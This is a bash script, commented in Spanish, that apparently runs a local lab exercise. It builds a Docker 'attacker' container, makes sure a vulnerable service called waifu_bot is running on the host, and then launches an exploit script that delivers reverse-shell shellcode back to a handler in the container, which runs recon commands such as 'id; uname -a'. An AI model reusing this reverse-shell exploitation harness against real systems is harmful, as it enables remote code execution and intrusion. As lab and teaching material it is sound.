#!/usr/bin/env bash
# simular_atacante_docker.sh — simula que el exploit se lanza desde OTRA
# maquina de la red (un contenedor Docker con su propia pila TCP/IP), sin
# necesidad de root ni de una segunda PC fisica.
#
# Toponomia:
#   [contenedor "atacante"]  handler (listener 9444) + exploit
#            |  172.17.0.1:9999 (victima waifu_bot en el host)
#   [host = victima]         waifu_bot  ->  reverse shell hacia la IP del
#                            contenedor:9444  (prueba de RCE real)
#
# El contenedor monta este directorio en /lab (solo lectura) y usa SU PROPIA
# IP (hostname -i) como LHOST del shellcode: exactamente lo que haria un
# atacante remoto real.
set -euo pipefail
DIR="$(cd "$(dirname "$0")" && pwd)"
IMAGE="waifu-atacante:latest"
HOST_PORT=9999
LPORT=9444

# --- 1) imagen del atacante (cacheada) ------------------------------------
if ! docker image inspect "$IMAGE" >/dev/null 2>&1; then
    echo "[*] construyendo imagen $IMAGE (solo la primera vez) ..."
    docker build -q -t "$IMAGE" -f "$DIR/Dockerfile.atacante" "$DIR"
fi

# IP de la victima desde el punto de vista del contenedor = gateway docker0.
GW_IP="$(docker network inspect bridge --format '{{(index .IPAM.Config 0).Gateway}}' 2>/dev/null || echo 172.17.0.1)"

# --- 2) la victima debe estar viva ----------------------------------------
if ! python3 -c "import socket;socket.create_connection(('127.0.0.1',$HOST_PORT),timeout=2)" 2>/dev/null; then
    echo "[!] waifu_bot no responde en 127.0.0.1:$HOST_PORT — lanzando supervisor"
    nohup "$DIR/supervisar_waifu.sh" >/dev/null 2>&1 &
    sleep 1
fi

# --- 3) ataque desde el contenedor -----------------------------------------
echo "[*] atacando $GW_IP:$HOST_PORT desde el contenedor (LHOST = IP del contenedor)"
docker run --rm \
    -v "$DIR:/lab:ro" \
    -w /lab \
    "$IMAGE" \
    bash -ec '
        LHOST="$(hostname -i | awk "{print \$1}")"
        echo "[atacante] mi IP: $LHOST  (el shellcode de la victima caera aqui:'"$LPORT"')"
        python3 /lab/handler_waifu.py --lport '"$LPORT"' --cmds "id; hostname; uname -a; hostname -I" &
        HAN=$!
        sleep 1
        python3 /lab/exploit_reverse_waifu.py \
            --target "'"$GW_IP"'" --port '"$HOST_PORT"' \
            --lhost "$LHOST" --lport '"$LPORT"'
        wait $HAN
    '